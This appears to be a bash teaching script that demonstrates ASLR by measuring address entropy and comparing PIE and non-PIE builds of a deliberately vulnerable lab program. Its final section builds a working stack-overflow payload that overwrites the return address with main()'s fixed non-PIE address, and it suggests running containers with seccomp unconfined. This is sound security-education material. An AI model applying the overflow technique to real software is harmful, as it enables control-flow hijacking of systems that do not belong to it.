#!/bin/bash
# aslr_demo.sh -- ASLR: mechanism, working case, circumvented case.
# Uses the shared vulnerable program in common/vuln.c.

set -e
SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"

WORKDIR=$(pwd)/aslr_demo
mkdir -p "$WORKDIR"
cp "$SCRIPT_DIR/common/vuln.c" "$WORKDIR/vuln.c"
cd "$WORKDIR"

# Detect once whether this container allows disabling ASLR per-process.
ASLR_OFF_OK=0
if setarch "$(uname -m)" -R true >/dev/null 2>&1; then
    ASLR_OFF_OK=1
fi

#############################################
# MECHANISM: entropy measurement
#############################################
echo "=============================================="
echo " MECHANISM: entropy measurement"
echo "=============================================="

cat > leak_addr.c << 'EOF'
#include <stdio.h>
int main() {
    int local;
    printf("%p\n", (void *)&local);
    return 0;
}
EOF
gcc -g -O0 -o leak_addr leak_addr.c

echo "--- 10 runs with ASLR ON (default) ---"
for i in $(seq 1 10); do ./leak_addr; done
echo

if [ "$ASLR_OFF_OK" -eq 1 ]; then
    echo "--- 10 runs with ASLR OFF (setarch -R, this process only) ---"
    for i in $(seq 1 10); do setarch "$(uname -m)" -R ./leak_addr; done
    echo "Expect: ON set varies every run; OFF set is identical every run."
else
    echo "--- ASLR OFF comparison skipped ---"
    echo "This container's seccomp profile blocks the personality() syscall"
    echo "setarch -R needs, so per-process ASLR disabling isn't available here."
    echo "Fix by relaunching the container with:"
    echo "  docker run --security-opt seccomp=unconfined -it <your-image>"
    echo "or:"
    echo "  docker run --sysctl kernel.randomize_va_space=0 -it <your-image>"
fi
echo

#############################################
# Build vuln.c variants
#############################################
gcc -g -O0 -fno-stack-protector -no-pie -z noexecstack -o vuln_nopie vuln.c
gcc -g -O0 -fno-stack-protector -pie    -z noexecstack -o vuln_pie   vuln.c

echo "=============================================="
echo " checksec comparison"
echo "=============================================="
if command -v checksec >/dev/null 2>&1; then
    echo "--- vuln_nopie ---"; checksec --file=vuln_nopie
    echo
    echo "--- vuln_pie ---";   checksec --file=vuln_pie
else
    echo "checksec not installed -- install with: sudo apt install checksec"
fi
echo

#############################################
# Working vs. disabled comparison
#############################################
FAKE_ADDR="BBBBBBBB"
PAYLOAD=$(python3 -c "print('A'*80 + '$FAKE_ADDR')")

echo "=============================================="
echo " TEST (DEFENSE WORKING): ASLR ON -- same payload, 3 runs"
echo "=============================================="
for i in 1 2 3; do
    echo "--- run $i ---"
    set +e
    ./vuln_nopie "$PAYLOAD"
    echo "Exit code: $?"
    set -e
done
echo "Expect: leaked buf address / crash behavior can shift between runs."
echo

echo "=============================================="
echo " TEST (CIRCUMVENTED CASE): ASLR OFF -- same payload, 3 runs"
echo "=============================================="
if [ "$ASLR_OFF_OK" -eq 1 ]; then
    for i in 1 2 3; do
        echo "--- run $i ---"
        set +e
        setarch "$(uname -m)" -R ./vuln_nopie "$PAYLOAD"
        echo "Exit code: $?"
        set -e
    done
    echo "Expect: identical leaked address and identical crash behavior every run."
else
    echo "Skipped -- setarch -R is unavailable in this container (see note above)."
fi
echo

#############################################
# REAL CIRCUMVENTED CASE: non-PIE fixed address, ASLR left ON
#############################################
echo "=============================================="
echo " TEST (REAL CIRCUMVENTED CASE): ASLR ON -- target a fixed, non-PIE address"
echo "=============================================="
echo "A non-PIE binary's code keeps a fixed address even with ASLR on; only"
echo "the stack, heap, and libraries are randomized."
echo

cp "$SCRIPT_DIR/common/vuln_stdin.c" vuln_stdin.c
gcc -g -O0 -fno-stack-protector -no-pie -z noexecstack -Wno-stringop-overflow -o vuln_nopie_stdin vuln_stdin.c
gcc -g -O0 -fno-stack-protector -pie    -z noexecstack -Wno-stringop-overflow -o vuln_pie_stdin   vuln_stdin.c

echo "Step 1: offset to return address"
echo "buf[64], no canary: 64 (buf) + 8 (saved x29) = 72 bytes to reach the"
echo "saved return address, per the standard -O0 aarch64 prologue layout."
OFFSET=72
echo

echo "Step 2: get main()'s fixed address (static, no execution needed)"
MAIN_ADDR=$(objdump -d vuln_nopie_stdin | grep -E '<main>:' | awk '{print $1}')
echo "main() address: 0x$MAIN_ADDR"
echo

echo "Step 3: build payload -- filler + main()'s address, delivered via stdin"
python3 - "$OFFSET" "$MAIN_ADDR" > redirect_payload.bin << 'PYEOF'
import sys, struct
offset = int(sys.argv[1])
addr = int(sys.argv[2], 16)
payload = b'A' * offset + struct.pack("<Q", addr)
sys.stdout.buffer.write(payload)
PYEOF
echo "Payload written to redirect_payload.bin ($(wc -c < redirect_payload.bin) bytes)"
echo

echo "--- Run against vuln_nopie_stdin, 3 times, ASLR fully ON ---"
echo "Command: ./vuln_nopie_stdin < redirect_payload.bin"
for i in 1 2 3; do
    echo "--- run $i ---"
    set +e
    ./vuln_nopie_stdin < redirect_payload.bin
    echo "Exit code: $?"
    set -e
done
echo "Expect: prints twice, exit code 0, every run -- main() never moved."
echo

echo "--- Same exact payload against vuln_pie_stdin (PIE enabled) ---"
echo "Command: ./vuln_pie_stdin < redirect_payload.bin"
set +e
./vuln_pie_stdin < redirect_payload.bin
echo "Exit code: $?"
set -e
echo "Expect: a crash -- main()'s address moved once the binary is PIE."
echo

echo "=============================================="
echo " Demo complete."
echo "=============================================="
